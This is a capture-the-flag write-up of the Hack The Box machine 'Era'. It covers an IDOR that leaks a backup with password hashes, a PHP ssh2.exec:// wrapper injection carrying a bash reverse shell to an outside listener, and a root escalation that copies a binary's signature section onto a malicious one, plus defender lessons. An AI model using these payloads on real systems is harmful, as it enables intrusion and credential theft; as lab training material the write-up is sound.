---
aliases: ["/writeups/htb-era/"]
title: "HTB — Era"
date: 2026-11-21
side: "red"
summary: "An IDOR on a file-download app leaks a site backup with bcrypt hashes, a PHP ssh2.exec:// wrapper injected through the download's format parameter gives RCE, and a root cron that only checks a binary's embedded signature section is defeated by copying that section onto a malicious binary."
tags: ["htb-machine", "idor", "php-wrappers", "ssh2", "linux-privesc", "cron"]
---
**Box:** Era &nbsp;·&nbsp; **OS:** Linux &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.10.11.79

{{< figure src="solved.png" alt="HTB solved badge for Era" class="solved-badge" >}}

Era is a three-act Linux box: an IDOR that leaks a backup full of password hashes, a PHP stream-wrapper injection that turns a download feature into remote code execution, and a root escalation against a "signature check" that validates the wrong thing.

## Recon

```bash
sudo nmap -sC -sV 10.10.11.79
```

FTP (21) and nginx (80) redirecting to `era.htb`. VHOST fuzzing finds a second host, `file.era.htb`:

```bash
gobuster vhost -u http://era.htb/ -w .../subdomains-top1million-5000.txt --append-domain
# file.era.htb  Status: 200
```

{{< figure src="01-file-era.png" alt="The file.era.htb file-sharing application" caption="file.era.htb — a PHP file-sharing app with login, register and download features." >}}

Directory brute-forcing the PHP app surfaces the auth and file-handling endpoints:

{{< figure src="02-login.png" alt="file.era.htb login page" caption="login.php / register.php — the app's authentication surface." >}}

{{< figure src="03-app.png" alt="The authenticated file-management view" caption="download.php / upload.php / manage.php — gated behind login." >}}

## Foothold — IDOR → backup → cracked hashes → ssh2 RCE

After registering, `download.php?id=` is an insecure direct object reference. Fuzzing the ID range returns files belonging to other users:

```bash
ffuf -u http://file.era.htb/download.php?id=FUZZ \
  -H "Cookie: PHPSESSID=..." -w <(seq 0 5100) -fr 'File Not Found'
# id 54 and id 150 → signing.zip and site-backup-30-08-24.zip
```

The site backup contains `filedb.sqlite` with the user table and bcrypt hashes. A couple fall to rockyou:

```bash
sqlite3 filedb.sqlite 'select * from users;'
hashcat --username -m 3200 filedb.hashes /usr/share/wordlists/rockyou.txt
# eric:america     yuri:mustang
```

`yuri` can log in over **FTP**, where the home directory holds server config and the PHP extension modules — including `ssh2.so`. That's the hint: the app's `download.php` supports a `format` parameter that gets passed to a PHP stream wrapper, and with the `ssh2` extension loaded, the `ssh2.exec://` wrapper executes commands. Using the cracked `eric:america` credentials against `localhost`:

{{< figure src="04-ssh2-wrapper.png" alt="Triggering the ssh2.exec stream wrapper through download.php" caption="Injecting an ssh2.exec:// wrapper through the download format parameter." >}}

```text
GET /download.php?id=54&show=true&format=ssh2.exec://eric:america@localhost:22/
    bash+-c+"bash+-i+>%26+/dev/tcp/10.10.14.255/9001+0>%261"%23
```

That lands a reverse shell as **eric**, and the user flag:

```bash
nc -lvnp 9001
# eric@era:~$ cat user.txt
```

## Privilege escalation — the "signature check" that isn't

`eric` is in the `devs` group, which owns `/opt/AV/periodic-checks/`. `pspy` shows a root cron that, every minute, "verifies" the `monitor` binary before running it — by dumping an ELF section called `.text_sig`, ASN.1-parsing it, and grepping for the string `Era Inc.`:

```text
UID=0 ... objcopy --dump-section .text_sig=... /opt/AV/periodic-checks/monitor
UID=0 ... openssl asn1parse -inform DER -in text_sig_section.bin
UID=0 ... grep -oP (?<=UTF8STRING :)Era Inc.
UID=0 ... /opt/AV/periodic-checks/monitor
```

The check never verifies a *signature* — it only checks that an attacker-copyable section contains a fixed string. Since `devs` can write `monitor`, build a malicious binary and graft the original's `.text_sig` section onto it so the grep still passes:

```bash
# save the valid section from the real binary first
objcopy --dump-section .text_sig=text_sig /opt/AV/periodic-checks/monitor
# compile a root reverse shell, attach the "signature", and replace monitor
gcc shell.c -o shell
objcopy --add-section .text_sig=text_sig shell
cp shell monitor
```

Next cron tick runs `monitor` as root:

```bash
nc -lvnp 4444
# root@era:~#
cat /root/root.txt
```

## What a defender should have caught

- **An IDOR on file downloads.** `download.php?id=` with no ownership check hands every user's files to anyone. Enforce per-object authorization server-side, not just "is the user logged in."
- **A user-controlled stream wrapper.** Passing a request parameter into a PHP stream function lets an attacker reach `ssh2.exec://`, `php://`, `expect://` and friends. Never let user input choose the wrapper or scheme; allow-list formats explicitly.
- **Reused, crackable passwords in a reachable backup.** The backup was downloadable, the bcrypt passwords were rockyou-weak, and they reused to FTP/SSH. Keep backups off web-reachable paths and enforce strong, unique credentials.
- **A home-grown "signature" that checks a string, not a signature.** The cron trusted a section any writer could copy. Verify real cryptographic signatures over the whole file with a key the attacker can't reach — and don't let a non-root group own a directory whose contents root executes.
